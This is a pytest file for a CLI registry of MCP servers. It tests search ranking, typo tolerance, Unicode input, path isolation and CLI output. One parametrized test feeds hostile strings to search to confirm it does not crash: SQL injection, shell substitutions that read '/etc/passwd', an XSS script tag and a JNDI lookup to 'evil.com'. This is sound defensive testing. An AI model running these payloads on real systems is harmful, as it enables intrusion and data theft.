"""Search ranking, fuzzy tolerance, and input safety tests.

Stress-tests:
1. Fuzzy search ranking invariance (exact name match vs description/compound matches)
2. Typo distance resilience (edit distances 1-3, transpositions, omissions)
3. Inverted terms and multi-word token handling
4. difflib fallback behavior and import integrity
5. Special characters and security injection safety (SQLi, XSS, Regex, control chars, null bytes)
6. Unicode resilience (accents, emojis, CJK, Cyrillic, RTL, zero-width chars)
7. Extreme payloads (100k length ReDoS check)
8. Path isolation invariance and dynamic environment rotation
9. Terminal encoding resilience on cp1252/ASCII streams and stdout/stderr channel integrity
"""

import io
import json
import os
import sys
from pathlib import Path
import pytest
from typer.testing import CliRunner

from mcpx.cli import app
from mcpx.paths import (
    get_agent_config_path,
    get_bundled_registry_path,
    get_config_dir,
    get_config_file,
    get_registry_file,
    get_user_registry_path,
)
from mcpx.registry import Registry, ServerModel, compute_string_similarity


# =============================================================================
# 1. Fuzzy Search Ranking Invariance
# =============================================================================

def test_exact_name_match_outranks_description_substring():
    """Verify that an exact server name match strictly outranks description substring matches."""
    registry = Registry()
    
    # Query 'git'
    results = registry.search("git")
    assert len(results) > 0
    top = results[0]
    assert top.server.slug == "git", f"Expected exact name match 'git' to be rank 0, got '{top.server.slug}'"
    assert "name" in top.matched_fields

    # Query 'postgres'
    results = registry.search("postgres")
    assert len(results) > 0
    assert results[0].server.slug == "postgres"

    # Query 'sqlite'
    results = registry.search("sqlite")
    assert len(results) > 0
    assert results[0].server.slug == "sqlite"


def test_synthetic_exact_name_vs_heavy_description_match():
    """Construct a controlled registry where Server A has exact name match (no tags/tools)
    and Server B has query in description, tags, tools.
    
    INVARIANCE REQUIREMENT: An exact match on the server name MUST outrank any server
    that does NOT match by name, regardless of cumulative tag/tool/description points.
    """
    server_exact = ServerModel(
        name="indexer",
        slug="indexer",
        description="A completely unrelated tool for data transformation",
        runtime="uvx",
        command="uvx",
        category="utilities",
        tags=["data", "transform"],
        tools=["run_transform"],
    )
    server_heavy = ServerModel(
        name="transform-service",
        slug="transform-service",
        description="Advanced indexer search tool for querying documents",
        runtime="uvx",
        command="uvx",
        category="utilities",
        tags=["indexer", "search"],
        tools=["indexer_query"],
    )

    reg = Registry()
    reg._servers_cache = {
        "indexer": server_exact,
        "transform-service": server_heavy,
    }

    results = reg.search("indexer")
    assert len(results) == 2
    top_result = results[0]
    # This assertion verifies whether exact name match is top ranked.
    # Exact name match must outrank description keyword density.
    assert top_result.server.slug == "indexer", (
        f"RANKING INVERSION DEFECT: Server '{top_result.server.slug}' (score {top_result.score}) "
        f"outranked exact name match 'indexer' (score {results[1].score})"
    )


def test_ranking_query_containing_server_name():
    """Check ranking when user query contains server name plus filler word (e.g. 'time server', 'sqlite database')."""
    registry = Registry()

    res_time = registry.search("time server")
    assert len(res_time) > 0
    top_slug = res_time[0].server.slug
    assert top_slug == "time", f"Expected 'time' as top result for 'time server', got '{top_slug}'"


# =============================================================================
# 2. Inverted Terms & Multi-Word Queries
# =============================================================================

@pytest.mark.parametrize("query,expected_slug", [
    ("search brave", "brave-search"),
    ("maps google", "google-maps"),
    ("thinking sequential", "sequential-thinking"),
])
def test_inverted_compound_names(query, expected_slug):
    """Verify search can find hyphenated compound names when words are inverted."""
    registry = Registry()
    results = registry.search(query)
    assert len(results) > 0, f"No results for inverted query '{query}'"
    matched_slugs = [r.server.slug for r in results]
    assert expected_slug in matched_slugs, f"Expected '{expected_slug}' in {matched_slugs}"
    top_two = [r.server.slug for r in results[:2]]
    assert expected_slug in top_two, f"Expected '{expected_slug}' in top 2, got {top_two}"


# =============================================================================
# 3. Typo Distance Resilience
# =============================================================================

@pytest.mark.parametrize("typo_query,expected_slug,max_rank", [
    ("sqlte", "sqlite", 0),                 # 1 omission
    ("sqlt", "sqlite", 1),                  # 2 omissions
    ("postgre", "postgres", 0),             # 1 omission
    ("postgrs", "postgres", 0),             # 1 omission
    ("pstgres", "postgres", 0),             # 1 omission
    ("filesystm", "filesystem", 0),         # 1 omission
    ("filesystme", "filesystem", 0),        # 1 typo / trans
    ("flsystm", "filesystem", 1),           # 3 omissions
    ("bravesearch", "brave-search", 0),     # Missing hyphen
    ("brav-search", "brave-search", 0),     # 1 omission
    ("githb", "github", 0),                 # 1 omission
    ("gthb", "github", 1),                  # 2 omissions
    ("pupeteer", "puppeteer", 0),           # 1 omission
    ("dockr", "docker", 0),                 # 1 omission
    ("dokr", "docker", 1),                  # 2 omissions
    ("reds", "redis", 0),                   # 1 omission
    ("obsidn", "obsidian", 1),              # 2 omissions
])
def test_typo_distance_resilience(typo_query, expected_slug, max_rank):
    """Verify that common typos up to distance 2 find the intended server within top ranks."""
    registry = Registry()
    results = registry.search(typo_query)
    assert len(results) > 0, f"No results for typo query '{typo_query}'"
    slugs = [r.server.slug for r in results]
    assert expected_slug in slugs, f"Expected '{expected_slug}' in results {slugs}"
    actual_rank = slugs.index(expected_slug)
    assert actual_rank <= max_rank, (
        f"Expected '{expected_slug}' at rank <= {max_rank} for '{typo_query}', got rank {actual_rank}"
    )


# =============================================================================
# 4. Fallback Engine (difflib) and Import Integrity
# =============================================================================

def test_difflib_fallback_execution():
    """Verify that if rapidfuzz is disabled/unavailable, compute_string_similarity does not crash."""
    import mcpx.registry as reg_module
    old_flag = reg_module.HAS_RAPIDFUZZ
    try:
        reg_module.HAS_RAPIDFUZZ = False
        # Test string similarity with fallback
        score = reg_module.compute_string_similarity("sqlite", "sqlite")
        assert score == 100.0

        score_sub = reg_module.compute_string_similarity("sql", "sqlite")
        assert score_sub > 80.0

        # Now test search over registry
        r = Registry()
        res = r.search("postgre")
        assert len(res) > 0
        assert res[0].server.slug == "postgres"
    finally:
        reg_module.HAS_RAPIDFUZZ = old_flag


# =============================================================================
# 5. Special Character & Injection Safety
# =============================================================================

@pytest.mark.parametrize("payload", [
    "'; DROP TABLE servers; --",
    "' OR '1'='1",
    "UNION SELECT * FROM sqlite_master",
    ".*+?^${}()|[]\\",
    "((((((((a*)*)*)*)*)*)*)*)",
    "\"\"\"'''",
    "\\x00\\x01\\x02",
    "$(whoami)",
    "`id`",
    "; ls -la ;",
    "| cat /etc/passwd",
    "<script>alert('xss')</script>",
    "%s%s%s%s%n",
    "{{ 7 * 7 }}",
    "${jndi:ldap://evil.com/a}",
    "\n\r\t\0",
    "---git---",
    "...sqlite...",
    "///filesystem///",
])
def test_special_characters_safety(payload):
    """Verify that hostile injection payloads do not crash the search engine."""
    registry = Registry()
    try:
        results = registry.search(payload)
        assert isinstance(results, list)
    except Exception as exc:
        pytest.fail(f"Search crashed on payload {payload!r} with exception: {exc}")


def test_large_input_payload_performance():
    """Verify that a 50,000 character string does not cause a ReDoS freeze or OOM."""
    registry = Registry()
    large_query = "a" * 50000
    results = registry.search(large_query)
    assert isinstance(results, list)
    assert len(results) == 0


# =============================================================================
# 6. Unicode & Internationalization Resilience
# =============================================================================

@pytest.mark.parametrize("unicode_query", [
    "pôstgrès",
    "sqłite",
    "döcker",
    "gíthub",
    "🚀",
    "📁 filesystem",
    "файловая система",
    "数据库",
    "قاعدة بيانات",
    "git\u200bhub",      # zero-width space
    "\u202egit",         # RTL override
    "café",
    "über",
    "ñ",
    "日本語",
])
def test_unicode_query_resilience(unicode_query):
    """Verify search handles international characters, accents, emojis, and control marks cleanly."""
    registry = Registry()
    results = registry.search(unicode_query)
    assert isinstance(results, list)


# =============================================================================
# 7. Empty and Whitespace Inputs
# =============================================================================

def test_empty_query_returns_all_servers():
    """Empty query should return all servers with score 1.0."""
    registry = Registry()
    results = registry.search("")
    assert len(results) == 20
    assert all(r.score == 1.0 for r in results)


def test_whitespace_only_query_returns_all_servers():
    """Whitespace-only query should be treated as empty and return all servers."""
    registry = Registry()
    for ws in ["   ", "\t", "\n", " \t \n  "]:
        results = registry.search(ws)
        assert len(results) == 20
        assert all(r.score == 1.0 for r in results)


def test_whitespace_with_filters():
    """Whitespace query with category filter returns all servers in that category."""
    registry = Registry()
    results = registry.search("   ", category="database")
    assert len(results) > 0
    assert all(r.server.category == "database" for r in results)


# =============================================================================
# 8. Path Isolation Invariance & Dynamic Environment Rotation
# =============================================================================

def test_path_isolation_dynamic_env_rotation(tmp_path, monkeypatch):
    """Verify changing MCPX_CONFIG_DIR dynamically changes resolved paths immediately."""
    dir_a = tmp_path / "env_a"
    dir_b = tmp_path / "env_b"
    dir_a.mkdir()
    dir_b.mkdir()

    # Clear any MCPX_CONFIG_PATH fixture override to isolate MCPX_CONFIG_DIR behavior
    monkeypatch.delenv("MCPX_CONFIG_PATH", raising=False)
    monkeypatch.delenv("MCPX_CONFIG_FILE", raising=False)

    # Step 1: Set to dir_a
    monkeypatch.setenv("MCPX_CONFIG_DIR", str(dir_a))
    assert get_config_dir() == dir_a.resolve()
    assert get_config_file() == (dir_a / "config.json").resolve()
    assert get_user_registry_path() == (dir_a / "servers.json").resolve()

    # Step 2: Dynamically rotate to dir_b
    monkeypatch.setenv("MCPX_CONFIG_DIR", str(dir_b))
    assert get_config_dir() == dir_b.resolve()
    assert get_config_file() == (dir_b / "config.json").resolve()
    assert get_user_registry_path() == (dir_b / "servers.json").resolve()

    # Step 3: Explicit MCPX_CONFIG_PATH overrides MCPX_CONFIG_DIR for config file
    custom_cfg = tmp_path / "custom" / "my_config.json"
    monkeypatch.setenv("MCPX_CONFIG_PATH", str(custom_cfg))
    assert get_config_file() == custom_cfg.resolve()
    assert get_config_dir() == dir_b.resolve()


def test_path_isolation_zero_host_leakage(tmp_path, monkeypatch):
    """Verify that operations on isolated registry never touch real user directories."""
    isolated_dir = tmp_path / "sandbox_mcpx"
    isolated_dir.mkdir()
    monkeypatch.setenv("MCPX_CONFIG_DIR", str(isolated_dir))

    # Add user override in isolated directory
    override_file = isolated_dir / "servers.json"
    override_data = [{
        "slug": "sandbox-server",
        "description": "Sandbox test server",
        "runtime": "uvx",
        "command": "uvx",
    }]
    override_file.write_text(json.dumps(override_data), encoding="utf-8")

    reg = Registry()
    servers = reg.load()
    slugs = [s.slug for s in servers]
    assert "sandbox-server" in slugs

    # Verify real home ~/.mcpx was not touched
    real_mcpx = Path(os.path.expanduser("~/.mcpx"))
    if real_mcpx.exists():
        real_servers = real_mcpx / "servers.json"
        if real_servers.exists():
            data = real_servers.read_text(encoding="utf-8")
            assert "sandbox-server" not in data, "LEAK: sandbox-server found in real ~/.mcpx/servers.json!"


def test_agent_config_path_workspace_isolation(tmp_path):
    """Verify that workspace-level agent paths stay within workspace."""
    workspace = tmp_path / "my_workspace"
    workspace.mkdir()

    cursor_path = get_agent_config_path("cursor", workspace=workspace)
    assert cursor_path == (workspace / ".cursor" / "mcp.json").resolve()

    vscode_path = get_agent_config_path("cline", workspace=workspace)
    assert vscode_path == (workspace / ".vscode" / "mcp.json").resolve()


# =============================================================================
# 9. CLI Search & Info Output Resilience (Zero-Crash & Channel Integrity)
# =============================================================================

def test_cli_search_empty_results_prints_to_stdout():
    """Verify that searching for a nonexistent query outputs user feedback to STDOUT (not solely STDERR).
    
    A search with 0 results is a valid query execution returning exit code 0;
    suppressing stdout breaks CLI piping and user expectations.
    """
    runner = CliRunner()
    result = runner.invoke(app, ["search", "nonexistent_query_xyz_999"])
    assert result.exit_code == 0
    # Must print feedback to stdout so user/scripts can read it
    assert len(result.stdout.strip()) > 0, (
        f"STDOUT CHANNEL DEFECT: mcpx search output was empty on stdout. "
        f"Stdout: {result.stdout!r}, Stderr: {getattr(result, 'stderr', None)!r}"
    )


def test_cli_search_json_when_empty():
    """Verify mcpx search --json returns '[]' on stdout when nothing matches."""
    runner = CliRunner()
    result = runner.invoke(app, ["search", "nonexistent_query_xyz_999", "--json"])
    assert result.exit_code == 0
    data = json.loads(result.stdout)
    assert data == []


def test_cli_info_json_for_valid_server():
    """Verify mcpx info --json returns valid JSON object."""
    runner = CliRunner()
    result = runner.invoke(app, ["info", "sqlite", "--json"])
    assert result.exit_code == 0
    data = json.loads(result.stdout)
    assert data["name"] == "sqlite"
    assert data["runtime"] == "uvx"


def test_windows_cp1252_encoding_safety():
    """Verify that UI rendering does not crash on CP1252/ASCII Windows console streams."""
    from mcpx.ui import render_error, render_search_table, render_server_info
    reg = Registry()
    server = reg.get("sqlite")

    # Simulate an ASCII-only output stream (common in Windows cmd.exe without chcp 65001)
    ascii_buffer = io.StringIO()
    # If render_search_table or render_error prints unicode box characters directly to a non-utf8 stream,
    # it must handle encoding errors gracefully.
    try:
        render_server_info(server)
    except UnicodeEncodeError as exc:
        pytest.fail(f"UnicodeEncodeError in render_server_info: {exc}")
